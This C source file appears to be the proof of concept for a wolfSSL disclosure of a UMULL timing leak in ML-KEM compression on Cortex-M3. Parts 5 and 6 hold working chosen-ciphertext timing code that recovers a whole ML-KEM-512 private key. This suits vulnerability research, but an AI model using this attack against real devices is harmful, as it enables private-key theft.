// Proof of concept for the wolfSSL vulnerability report: secret-dependent UMULL timing in ML-KEM ciphertext
// compression on Cortex-M3. Runs on a NUCLEO-F207ZG (STM32F207ZG, Cortex-M3). See README.md.
//
// It shows the input-dependent timing of the compression multiply, measured with the DWT cycle counter, in six
// parts:
//   1. the exact compiled instruction  umull lo, hi, v, 0x680bb000  over every coefficient value v in [0, 3328];
//   2. wolfCrypt's TO_COMP_WORD_10 compression macro, copied verbatim from wolfcrypt/src/wc_mlkem_poly.c, over a
//      256-coefficient polynomial with a chosen number of zero coefficients;
//   3. the real library: a known-answer keygen/encapsulate/decapsulate with wolfCrypt 5.9.4, to prove the library
//      builds and runs and that the measured compression is the production code (confirmed from the linked ELF by
//      check_wolfssl_mlkem_umull.py);
//   4. the whole wc_MlKemKey_Decapsulate, timed end to end over many valid ciphertexts, showing the leak surfaces
//      in the full operation (cycle-exact, 1 cycle faster per zero coefficient of the re-encrypted u');
//   5. a full local attack: one private-key coefficient recovered from the decapsulation timing alone, via chosen
//      ciphertexts, with no access to the key and no modification of wolfCrypt (verified against kat_s0.h);
//   6. the same attack extended to the WHOLE ML-KEM-512 private key (all 512 coefficients of s[0] and s[1]), via a
//      monomial-shift construction; ~6144 decapsulations, a few minutes at 16 MHz (set PART6_FULL_KEY 0 to skip).
#include <stdint.h>
#include <stdio.h>
#include <string.h>

#include <wolfssl/options.h>  /* carries WOLFSSL_HAVE_MLKEM etc. from the library's build configuration */
#include <wolfssl/wolfcrypt/settings.h>
#include <wolfssl/wolfcrypt/wc_mlkem.h>

#include "kat.h"

#define DWT_CYCCNT (*(volatile uint32_t*)0xE0001004u)

#define WOLFSSL_UMULL_CONSTANT 0x680bb000u  // low word of (MLKEM_V54 << 10), the second operand GCC emits
#define MLKEM_COEF_MAX         3328u
#define NREPT                  16
#define NRUNS                  3

// -- part 1: the instruction, exactly as the compiler emits it in the compression -----------------------------------
// 16 back-to-back  umull lo, hi, rn, rm  between two reads of the cycle counter, the coefficient as the first operand.
__attribute__((noinline, aligned(32))) static uint32_t time_umull(uint32_t rn, uint32_t rm){
  uint32_t t0, t1, lo, hi;
  __asm__ volatile(
    "ldr %[t0], [%[cyc]]\n\t"
    ".rept 16\n\t"
    "umull %[lo], %[hi], %[rn], %[rm]\n\t"
    ".endr\n\t"
    "ldr %[t1], [%[cyc]]\n\t"
    : [t0] "=&r"(t0), [t1] "=&r"(t1), [lo] "=&r"(lo), [hi] "=&r"(hi)
    : [rn] "r"(rn), [rm] "r"(rm), [cyc] "r"(&DWT_CYCCNT)
    : "memory");
  return t1 - t0;
}
__attribute__((noinline, aligned(32))) static uint32_t time_empty(void){
  uint32_t t0, t1;
  __asm__ volatile("ldr %[t0], [%[cyc]]\n\tldr %[t1], [%[cyc]]\n\t"
    : [t0] "=&r"(t0), [t1] "=&r"(t1) : [cyc] "r"(&DWT_CYCCNT) : "memory");
  return t1 - t0;
}
static uint32_t measure_umull(uint32_t rn, uint32_t rm, uint32_t overhead){
  uint32_t min = 0xffffffffu;
  for(unsigned i = 0; i < NRUNS; i++){ uint32_t t = time_umull(rn, rm); if(t < min) min = t; }
  return min - overhead;
}

static void part1_instruction(void){
  uint32_t overhead = 0xffffffffu;
  for(unsigned i = 0; i < NRUNS; i++){ uint32_t t = time_empty(); if(t < overhead) overhead = t; }
  uint32_t c0 = measure_umull(0u, WOLFSSL_UMULL_CONSTANT, overhead);
  // find the single non-zero timing and whether any coefficient in [1, 3328] departs from it
  uint32_t c1 = measure_umull(1u, WOLFSSL_UMULL_CONSTANT, overhead);
  uint32_t min_nz = c1, max_nz = c1;
  for(uint32_t v = 2; v <= MLKEM_COEF_MAX; v++){
    uint32_t c = measure_umull(v, WOLFSSL_UMULL_CONSTANT, overhead);
    if(c < min_nz) min_nz = c;
    if(c > max_nz) max_nz = c;
  }
  printf("\n1. instruction  umull lo, hi, v, 0x680bb000  (%d per measurement):\n", NREPT);
  printf("   v = 0      : %lu cycles for %d  (%lu.%02lu each)\n",
    (unsigned long)c0, NREPT, (unsigned long)(c0 / NREPT), (unsigned long)((c0 % NREPT) * 100 / NREPT));
  printf("   v in 1..3328: min %lu, max %lu cycles for %d  (%lu.%02lu each)\n",
    (unsigned long)min_nz, (unsigned long)max_nz, NREPT,
    (unsigned long)(min_nz / NREPT), (unsigned long)((min_nz % NREPT) * 100 / NREPT));
  printf("   => %s\n",
    (c0 < min_nz && min_nz == max_nz)
      ? "UMULL time variation confirmed, every non zero input takes the same larger time"
      : "unexpected, inspect");
}

// -- part 2: wolfCrypt's compression macro, copied verbatim from wolfcrypt/src/wc_mlkem_poly.c (5.9.4) ---------------
#define MLKEM_N        256
#define MLKEM_V54      0x4ebedda02ecUL
#define MLKEM_V54_HALF 0x200275f6ed00ecUL
typedef int16_t sword16_t;
typedef uint64_t word64_t;
#define TO_COMP_WORD_10(v, i, j, k) \
    (sword16_t)((((MLKEM_V54 << 10) * (word64_t)(v)[(i) * MLKEM_N + (j) + (k)]) + \
               MLKEM_V54_HALF) >> 54)

// compress 256 coefficients exactly as mlkem_vec_compress_10_c does, timed. kept noinline so the umull is not folded.
__attribute__((noinline)) static uint32_t compress256(const sword16_t* v, volatile sword16_t* out){
  uint32_t t0 = DWT_CYCCNT;
  for(unsigned k = 0; k < MLKEM_N; k++) out[k] = TO_COMP_WORD_10(v, 0, 0, k);
  return DWT_CYCCNT - t0;
}

static void part2_macro(void){
  static sword16_t v[MLKEM_N];
  static volatile sword16_t out[MLKEM_N];
  printf("\n2. Copy of original wolfCrypt TO_COMP_WORD_10 over 256 coefficients, by number of zero coefficients:\n");
  const unsigned nz[] = {0, 1, 64, 128, 256};
  uint32_t full = 0;
  for(unsigned n = 0; n < sizeof(nz) / sizeof(nz[0]); n++){
    for(unsigned k = 0; k < MLKEM_N; k++) v[k] = (k < nz[n]) ? 0 : 1;  // nz[n] zeros, rest non-zero (1)
    uint32_t best = 0xffffffffu;
    for(unsigned r = 0; r < NRUNS; r++){ uint32_t c = compress256(v, out); if(c < best) best = c; }
    if(n == 0) full = best;
    printf("   %3u zeros: %lu cycles  (%ld vs all-non-zero)\n",
      nz[n], (unsigned long)best, (long)best - (long)full);
  }
  printf("   => the compression gets faster as coefficients become zero (~1 cycle per zero)\n");
}

// -- part 3: the real wolfCrypt library (known-answer keygen / encapsulate / decapsulate) ---------------------------
static void part3_library(void){
  MlKemKey key;
  byte ct[WC_ML_KEM_512_CIPHER_TEXT_SIZE];
  byte ss_enc[WC_ML_KEM_SS_SZ], ss_dec[WC_ML_KEM_SS_SZ];
  int ret;
  printf("\n3. wolfCrypt 5.9.4 ML-KEM-512 known-answer check (proves the library runs):\n");
  ret = wc_MlKemKey_Init(&key, WC_ML_KEM_512, NULL, INVALID_DEVID);
  if(ret == 0) ret = wc_MlKemKey_MakeKeyWithRandom(&key, kat_keygen_seed, sizeof kat_keygen_seed);
  if(ret == 0) ret = wc_MlKemKey_EncapsulateWithRandom(&key, ct, ss_enc, kat_encaps_seed, sizeof kat_encaps_seed);
  if(ret == 0) ret = wc_MlKemKey_Decapsulate(&key, ss_dec, ct, sizeof ct);
  if(ret != 0){ printf("   wolfCrypt returned %d\n", ret); return; }
  int ss_ok = (memcmp(ss_dec, ss_enc, WC_ML_KEM_SS_SZ) == 0) && (memcmp(ss_dec, kat_ss, WC_ML_KEM_SS_SZ) == 0);
  printf("   shared secret matches the known-answer value: %s\n", ss_ok ? "yes" : "NO");
  printf("   => the compression measured above is the code this build runs in decapsulation\n");
  wc_MlKemKey_Free(&key);
}

// -- part 4: the WHOLE wc_MlKemKey_Decapsulate is cycle-exact and ciphertext-dependent ------------------------------
// The compression leak survives end to end. On this core a full decapsulation (~10^6 cycles, SHA3-dominated) has no
// data-dependent control flow other than the compression UMULL, and nothing here takes interrupts, so:
//   4a  for a fixed (key, ciphertext) the whole-decap cycle count is identical every run -- a 1-cycle difference is
//       therefore resolvable against the ~10^6-cycle total (refuting "the leak is lost in the noise");
//   4b  across distinct ciphertexts the whole-decap count moves in 1-cycle steps, tracking the number of zero
//       coefficients of the re-encrypted u' (the part-2 mechanism, now measured through the public API).
// All ciphertexts are valid (produced by EncapsulateWithRandom), so u' == the encapsulation's u and the shared
// secret always matches; no attack crafting is done or needed to show the timing is input-dependent.
#ifndef PART4_NCT
#define PART4_NCT    128  // distinct valid ciphertexts decapsulated in 4b
#endif
#ifndef PART4_NRUNS
#define PART4_NRUNS  3    // repeats per ciphertext in 4b; the minimum removes measurement noise (set 1 once jitter is 0)
#endif
#ifndef PART4_WARMUP
#define PART4_WARMUP 16   // encap+decap cycles that drive the heap allocator to the steady state 4b runs in
#endif

/* Set by part 4 from the whole-decap distribution: 1 if input-dependent timing was seen, 0 if the
 * library is constant-time (e.g. built with the Section-12 fix). Parts 5/6 stop early when it is 0. */
static int g_leak_observed = 0;

static void encap_seed(byte* seed, unsigned i){ memset(seed, 0, 32); seed[0] = (byte)i; seed[1] = (byte)(i >> 8); }

// minimum whole-decapsulation cycle count over `runs` back-to-back decapsulations of ct; writes the max via maxOut.
// returns 0 on error.
static uint32_t decap_min(MlKemKey* key, const byte* ct, word32 ctSz, byte* ss, unsigned runs, uint32_t* maxOut){
  uint32_t mn = 0xffffffffu, mx = 0;
  for(unsigned r = 0; r < runs; r++){
    uint32_t t0 = DWT_CYCCNT;
    int ret = wc_MlKemKey_Decapsulate(key, ss, ct, ctSz);
    uint32_t dt = DWT_CYCCNT - t0;
    if(ret != 0){ printf("   decap returned %d\n", ret); if(maxOut) *maxOut = 0; return 0; }
    if(dt < mn) mn = dt;
    if(dt > mx) mx = dt;
  }
  if(maxOut) *maxOut = mx;
  return mn;
}

static void part4_whole_decap(void){
  static MlKemKey key;
  static byte ct0[WC_ML_KEM_512_CIPHER_TEXT_SIZE], ct[WC_ML_KEM_512_CIPHER_TEXT_SIZE];
  static byte ss0[WC_ML_KEM_SS_SZ], ss_enc[WC_ML_KEM_SS_SZ], ss_dec[WC_ML_KEM_SS_SZ];
  byte seed[32];
  int ret;
  printf("\n4. whole wc_MlKemKey_Decapsulate timing (fixed ML-KEM-512 key):\n");

  ret = wc_MlKemKey_Init(&key, WC_ML_KEM_512, NULL, INVALID_DEVID);
  if(ret == 0) ret = wc_MlKemKey_MakeKeyWithRandom(&key, kat_keygen_seed, sizeof kat_keygen_seed);
  if(ret != 0){ printf("   setup returned %d\n", ret); return; }

  // Reference ciphertext ct0 (seed 0) -- the same one 4b's i=0 produces.
  encap_seed(seed, 0);
  ret = wc_MlKemKey_EncapsulateWithRandom(&key, ct0, ss0, seed, sizeof seed);
  if(ret != 0){ printf("   encaps returned %d\n", ret); wc_MlKemKey_Free(&key); return; }

  // 4a: reproducibility (jitter) and the heap-state baseline offset.
  // Time ct0 on the heap as it is now, then again after PART4_WARMUP encap+decap cycles reach 4b's steady state.
  uint32_t fmax, smax;
  uint32_t fresh  = decap_min(&key, ct0, sizeof ct0, ss_dec, 8, &fmax);
  int ok = (memcmp(ss_dec, ss0, WC_ML_KEM_SS_SZ) == 0);
  for(unsigned i = 0; i < PART4_WARMUP; i++){
    encap_seed(seed, 1000 + i);
    if(wc_MlKemKey_EncapsulateWithRandom(&key, ct, ss_enc, seed, sizeof seed) == 0)
      (void)wc_MlKemKey_Decapsulate(&key, ss_dec, ct, sizeof ct);
  }
  uint32_t steady = decap_min(&key, ct0, sizeof ct0, ss_dec, 8, &smax);
  ok = ok && (memcmp(ss_dec, ss0, WC_ML_KEM_SS_SZ) == 0);
  uint32_t jit = smax - steady;
  printf("   4a same ciphertext x8: fresh-heap min %lu (jitter %lu), after %d warm-ups min %lu (jitter %lu)  (ss %s)\n",
    (unsigned long)fresh, (unsigned long)(fmax - fresh), PART4_WARMUP,
    (unsigned long)steady, (unsigned long)jit, ok ? "ok" : "MISMATCH");
  if (jit == 0)
    printf("      => jitter 0: cycle-exact, so a 1-cycle leak is resolvable against the ~10^6-cycle whole-decap total\n");
  else
    printf("      => jitter %lu cycles (flash wait-state / ART nondeterminism, e.g. at 120 MHz): not cycle-exact per\n"
           "         decap, but the oracle below uses decap_min (minimum over repeats), which recovers the exact\n"
           "         cycle floor -- so the 1-cycle leak is still resolvable (4b and parts 5/6 confirm)\n",
           (unsigned long)jit);
  printf("      => fresh/steady gap %ld cycle(s): a check for a heap-allocation-state baseline shift, not a secret-dependent term\n",
    (long)steady - (long)fresh);

  // 4b: distribution across distinct valid ciphertexts, now on the steady heap, printed from the slow baseline down.
  uint32_t vals[32]; unsigned cnt[32]; unsigned nvals = 0;
  uint32_t gmin = 0xffffffffu, gmax = 0, mismatches = 0;
  for(unsigned i = 0; i < PART4_NCT; i++){
    encap_seed(seed, i);                                 // distinct deterministic encaps seed per ciphertext
    ret = wc_MlKemKey_EncapsulateWithRandom(&key, ct, ss_enc, seed, sizeof seed);
    if(ret != 0){ printf("   encaps[%u] returned %d\n", i, ret); break; }
    uint32_t best = decap_min(&key, ct, sizeof ct, ss_dec, PART4_NRUNS, NULL);
    if(best == 0) break;
    if(memcmp(ss_dec, ss_enc, WC_ML_KEM_SS_SZ) != 0) mismatches++;
    if(best < gmin) gmin = best;
    if(best > gmax) gmax = best;
    unsigned j;
    for(j = 0; j < nvals; j++){ if(vals[j] == best){ cnt[j]++; break; } }
    if(j == nvals && nvals < 32){ vals[nvals] = best; cnt[nvals] = 1; nvals++; }
  }
  printf("   4b distribution over %d valid ciphertexts (shared-secret mismatches: %lu); slow baseline = u' with no zero coeff:\n",
    PART4_NCT, (unsigned long)mismatches);
  for(uint32_t d = 0; gmax >= gmin && d <= gmax - gmin; d++){   // slow baseline first, then each 1-cycle-faster bin
    uint32_t c = gmax - d;
    for(unsigned j = 0; j < nvals; j++){
      if(vals[j] == c){
        if(d == 0) printf("      %lu cycles (baseline, 0 zero coeffs in u'): %u ciphertexts\n",
                     (unsigned long)c, cnt[j]);
        else       printf("      %lu cycles (%lu faster, ~%lu zero coeffs in u'): %u ciphertexts\n",
                     (unsigned long)c, (unsigned long)d, (unsigned long)d, cnt[j]);
      }
    }
  }
  g_leak_observed = (gmax != gmin);   /* input-dependent timing seen? (false => constant-time, e.g. patched) */
  if (g_leak_observed)
    printf("      => each zero coefficient of the re-encrypted u' makes the whole decapsulation exactly 1 cycle faster\n");
  else
    printf("      => all %d ciphertexts decapsulate in the SAME number of cycles: timing is INPUT-INDEPENDENT\n"
           "         (constant-time) -- the compression leak is absent (e.g. the Section-12 fix is applied)\n", PART4_NCT);
  wc_MlKemKey_Free(&key);
}

// -- part 5: recover one secret key coefficient on-device, from the decapsulation timing oracle alone ---------------
// A full, self-contained local attack: the firmware generates an ML-KEM-512 key, then -- using ONLY the whole-decap
// timing of chosen ciphertexts, never reading the key -- recovers one private-key coefficient s[0][j], and checks it
// against the independently-known value for this fixed test key (kat_s0.h, captured on host via a keygen hook).
//
// Mechanism (standard ML-KEM chosen-ciphertext / plaintext-checking construction, read through the UMULL leak):
//   Craft c=(c1,c2) with a sparse u (one Decompress_10 codeword beta at poly0/coeff0) and a v that pins every
//   decrypted message bit to 0 except the target bit j, whose value is Compress_1(dec4(e) - beta*s[0][j]). The
//   crafted c implicit-rejects, but decapsulation re-encrypts the decrypted message first, and the timing of that
//   re-encryption's compress_10 leaks #zeros(u'), which differs between the two candidate messages m0 (bit j=0) and
//   m1 (bit j=1). Timing therefore reveals the message bit; sweeping (e,beta) and hypothesis-testing over the 7
//   possible coefficient values recovers s[0][j]. Calibration uses beta=0 anchors (known message, reject path).
#include "kat_s0.h"
#define MLKEM_Q_   3329
#define MLKEM_QH_  1664
#define C1SZ       WC_ML_KEM_512_POLY_VEC_COMPRESSED_SZ   /* 640: c1 length (u) */

static int dec10(int d){ return (((d & 0x3ff) * MLKEM_Q_) + 512) >> 10; }   /* Decompress_10 */
static int dec4 (int e){ return (((e & 0xf ) * MLKEM_Q_) + 8  ) >> 4;  }    /* Decompress_4  */
static int msgbit(int w){ w = ((w % MLKEM_Q_) + MLKEM_Q_) % MLKEM_Q_; return ((((w) << 1) + MLKEM_QH_) / MLKEM_Q_) & 1; }
static int predict_bit(int d, int e, int s){ return msgbit(dec4(e) - dec10(d) * s); }

// craft c: sparse u codeword d at poly0/coeff0 (u[0][0]=dec10(d), else 0); v codeword e at coeff jpos (else 0)
static void craft_ct(byte* ct, int d, int jpos, int e){
  memset(ct, 0, WC_ML_KEM_512_CIPHER_TEXT_SIZE);
  ct[0] = (byte)(d & 0xff);            // Decompress_10 packs t0 = b0 | (b1<<8); coeff0 of poly0 = codeword d
  ct[1] = (byte)((d >> 8) & 0x03);
  byte* c2 = ct + C1SZ;                // Decompress_4 packs 2 coeffs/byte, low nibble = even coeff
  if (jpos & 1) c2[jpos >> 1] = (byte)((e & 0xf) << 4);
  else          c2[jpos >> 1] = (byte)(e & 0xf);
}

static void part5_key_recovery(void){
  static MlKemKey key;
  static byte ct[WC_ML_KEM_512_CIPHER_TEXT_SIZE], ss[WC_ML_KEM_SS_SZ];
  const int ELEVELS[] = {2,3,4,5,6};
  const int NE = (int)(sizeof ELEVELS / sizeof ELEVELS[0]);
  const int DMAX = 48;                 // beta = dec10(d) up to ~156 (< q/12, so non-target bits never flip)
  int ret;
  printf("\n5. on-device single-coefficient key recovery from the decapsulation timing oracle:\n");
  if (!g_leak_observed) {
    printf("   part 4 saw constant-time decapsulation (no leak): the oracle has nothing to read.\n");
    printf("   => ATTACK DOES NOT WORK on this build; stopping. (expected for patched wolfCrypt)\n");
    return;
  }

  ret = wc_MlKemKey_Init(&key, WC_ML_KEM_512, NULL, INVALID_DEVID);
  if (ret == 0) ret = wc_MlKemKey_MakeKeyWithRandom(&key, kat_keygen_seed, sizeof kat_keygen_seed);
  if (ret != 0){ printf("   setup returned %d\n", ret); return; }

  int j = kat_demo_target;             // well-conditioned target for this fixed key (from the host analysis)

  // Calibration (beta=0 anchors, reject path): craft decrypts to a KNOWN message, so we learn which decap time is
  // bit 0 (message m0, all-zero) and which is bit 1 (message m1 = e_j), without touching the key.
  craft_ct(ct, 0, j, 2);               // dec4(2)=416 -> msgbit=0 -> m0
  uint32_t T0 = decap_min(&key, ct, sizeof ct, ss, PART4_NRUNS, NULL);
  craft_ct(ct, 0, j, 5);               // dec4(5)=1040 -> msgbit=1 -> m1
  uint32_t T1 = decap_min(&key, ct, sizeof ct, ss, PART4_NRUNS, NULL);
  printf("   target s[0][%d]; timing anchors: decap(m0)=%lu, decap(m1)=%lu cycles (gap %ld)\n",
    j, (unsigned long)T0, (unsigned long)T1, (long)T1 - (long)T0);
  if (T0 == T1){ printf("   timing oracle does not separate the two messages for this target -- pick another j\n");
                 wc_MlKemKey_Free(&key); return; }

  // Sweep (e, beta); read the target message bit from decap timing (nearest anchor); hypothesis-test s in {-3..3}.
  int score[7] = {0}, npts = 0;
  for (int ei = 0; ei < NE; ei++) for (int d = 0; d <= DMAX; d += 4){
    craft_ct(ct, d, j, ELEVELS[ei]);
    uint32_t t = decap_min(&key, ct, sizeof ct, ss, PART4_NRUNS, NULL);
    uint32_t d0 = (t > T0) ? t - T0 : T0 - t, d1 = (t > T1) ? t - T1 : T1 - t;
    int bit = (d1 < d0) ? 1 : 0;       // nearer anchor wins (jitter is 0, so this is exact)
    npts++;
    for (int s = -3; s <= 3; s++) if (predict_bit(d, ELEVELS[ei], s) == bit) score[s + 3]++;
  }
  int reco = -3, snd = -1000;
  for (int s = -3; s <= 3; s++) if (score[s + 3] > score[reco + 3]) reco = s;
  for (int s = -3; s <= 3; s++) if (s != reco && score[s + 3] > snd) snd = score[s + 3];
  int truth = kat_s[j];

  printf("   hypothesis scores (s:matches of %d):", npts);
  for (int s = -3; s <= 3; s++) printf(" %+d:%d", s, score[s + 3]);
  printf("\n   recovered s[0][%d] = %+d from timing alone (unique argmax, margin %d)\n", j, reco, score[reco + 3] - snd);
  printf("   true      s[0][%d] = %+d (independent, from the fixed test key)\n", j, truth);
  printf("   => %s\n", (reco == truth && score[reco + 3] > snd)
      ? "KEY COEFFICIENT RECOVERED from the compression timing side channel, no key access"
      : "recovery inconclusive on this build -- see notes");
  wc_MlKemKey_Free(&key);
}

// -- part 6: recover the WHOLE ML-KEM-512 private key on-device, from the decapsulation timing oracle alone ---------
// Extends part 5 to all 512 coefficients of s = (s[0], s[1]) with a monomial shift: crafting u = beta*X^t at poly p
// maps any secret coefficient s[p][j] onto one fixed, well-separated message bit i0 (negacyclic ring, sign known),
// so a single calibrated message pair reads the entire key. Verified against kat_s[] (the fixed test key). This runs
// ~6144 decapsulations and takes a few minutes at 16 MHz; set PART6_FULL_KEY to 0 in poc.c to skip it.
#ifndef PART6_FULL_KEY
#define PART6_FULL_KEY 1
#endif
#ifndef PART6_NRUNS
#define PART6_NRUNS 3   // min over this many decaps per query: recovers the cycle floor when the clock jitters
#endif                  //   (e.g. 120 MHz flash/ART). Set 1 for max speed on a cycle-exact clock (16 MHz).

// craft u = codeword d at (poly p, coeff t); v = codeword e at coeff i0. (part-5 craft is the p=0,t=0 special case.)
static void craft_u(byte* ct, int p, int t, int d, int i0, int e){
  memset(ct, 0, WC_ML_KEM_512_CIPHER_TEXT_SIZE);
  int base = p * 320, g = t / 4, l = t % 4;            // Decompress_10: 4 codewords/5 bytes, codeword l at bit 10*l
  uint64_t val = (uint64_t)(d & 0x3ff) << (10 * l);
  for (int b = 0; b < 5; b++) ct[base + g * 5 + b] = (byte)(val >> (8 * b));
  byte* c2 = ct + C1SZ;                                 // Decompress_4: 2 codewords/byte
  if (i0 & 1) c2[i0 >> 1] = (byte)((e & 0xf) << 4);
  else        c2[i0 >> 1] = (byte)(e & 0xf);
}

static void part6_full_key(void){
  static MlKemKey key;
  static byte ct[WC_ML_KEM_512_CIPHER_TEXT_SIZE], ss[WC_ML_KEM_SS_SZ];
  static signed char rec[512];
  const int ELEVELS[] = {3,4,5}, NE = 3;
  const int DVALS[]   = {0,24,48,72}, ND = 4;           // beta = dec10(d) up to ~234 (< q/4 for |3*beta|)
  int ret;
  printf("\n6. FULL ML-KEM-512 private-key recovery from the decapsulation timing oracle (both s[0] and s[1]):\n");
  if (!g_leak_observed) {
    printf("   part 4 saw constant-time decapsulation (no leak): the oracle has nothing to read.\n");
    printf("   => ATTACK DOES NOT WORK on this build; stopping. (expected for patched wolfCrypt)\n");
    return;
  }

  ret = wc_MlKemKey_Init(&key, WC_ML_KEM_512, NULL, INVALID_DEVID);
  if (ret == 0) ret = wc_MlKemKey_MakeKeyWithRandom(&key, kat_keygen_seed, sizeof kat_keygen_seed);
  if (ret != 0){ printf("   setup returned %d\n", ret); return; }

  // Warm-up: the FIRST decapsulation of a fresh key pays a one-time ~158k-cycle cost (matrix A is generated and
  // cached into the key on first use). Run a few throwaway decaps so every measured time below is at the warm,
  // steady-state baseline -- otherwise the T0 anchor alone would be measured cold and wreck the calibration.
  craft_u(ct, 0, 0, 0, 1, 2);
  for (int w = 0; w < 4; w++) (void)decap_min(&key, ct, sizeof ct, ss, 1, NULL);

  // Calibrate once: T0 = decap time for message m0 (all-zero); find a message bit i0 whose m1=e_i0 separates.
  craft_u(ct, 0, 0, 0, 1, 2);                           // d=0 -> u=0, v_1=dec4(2)=416 (bit 0) -> message all-zero
  uint32_t T0 = decap_min(&key, ct, sizeof ct, ss, PART6_NRUNS, NULL);
  int i0 = -1; uint32_t T1 = 0;
  for (int i = 1; i < 64; i++){
    craft_u(ct, 0, 0, 0, i, 5);                         // d=0, v_i=dec4(5)=1040 (bit 1) -> message e_i
    uint32_t t = decap_min(&key, ct, sizeof ct, ss, PART6_NRUNS, NULL);
    if (t != T0){ i0 = i; T1 = t; break; }
  }
  if (i0 < 0){ printf("   no separating message bit found in [1,64)\n"); wc_MlKemKey_Free(&key); return; }
  printf("   message bit i0=%d; anchors decap(m0)=%lu, decap(m1)=%lu cycles (gap %ld); %d queries/coefficient\n",
    i0, (unsigned long)T0, (unsigned long)T1, (long)T1 - (long)T0, NE * ND);

  int correct = 0, queries = 0;
  for (int p = 0; p < 2; p++) for (int j = 0; j < 256; j++){
    int t = (((i0 - j) % 256) + 256) % 256;             // monomial shift so s[p][j] lands on message bit i0
    int sign = (j <= i0) ? 1 : -1;                      // negacyclic sign (X^256 = -1)
    int score[7] = {0};
    for (int ei = 0; ei < NE; ei++) for (int di = 0; di < ND; di++){
      int d = DVALS[di], e = ELEVELS[ei];
      craft_u(ct, p, t, d, i0, e);
      uint32_t tm = decap_min(&key, ct, sizeof ct, ss, PART6_NRUNS, NULL); queries++;
      uint32_t a0 = (tm > T0) ? tm - T0 : T0 - tm, a1 = (tm > T1) ? tm - T1 : T1 - tm;
      int bit = (a1 < a0) ? 1 : 0;
      for (int s = -3; s <= 3; s++) if (msgbit(dec4(e) - sign * dec10(d) * s) == bit) score[s + 3]++;
    }
    int ro = -3; for (int s = -3; s <= 3; s++) if (score[s + 3] > score[ro + 3]) ro = s;
    rec[p * 256 + j] = (signed char)ro;
    if (ro == kat_s[p * 256 + j]) correct++;
  }
  printf("   recovered %d/512 private-key coefficients correctly from timing alone (%d chosen ciphertexts x %d reps = %d decaps)\n",
    correct, queries, PART6_NRUNS, queries * PART6_NRUNS);
  printf("   recovered key s = s[0] || s[1]:");
  for (int i = 0; i < 512; i++){ if (i % 32 == 0) printf("\n    "); printf("%2d ", rec[i]); }
  printf("\n   => %s\n", (correct == 512)
      ? "ENTIRE ML-KEM-512 PRIVATE KEY RECOVERED from the compression timing side channel, no key access"
      : "partial recovery -- see the per-coefficient counts above");
  wc_MlKemKey_Free(&key);
}

#ifndef WOLFSSL_BUILD_NAME
#define WOLFSSL_BUILD_NAME "unknown (define via the Makefile)"
#endif

void poc_run(void){
  printf("\n==== wolfSSL ML-KEM compression UMULL timing PoC (Cortex-M3) ====\n");
  printf("linked wolfCrypt build: %s  (part 4 below says whether it is leaky or constant-time)\n",
         WOLFSSL_BUILD_NAME);
  part1_instruction();
  part2_macro();
  part3_library();
  part4_whole_decap();
  part5_key_recovery();
#if PART6_FULL_KEY
  part6_full_key();
#endif
  printf("\n==== done ====\n");
}
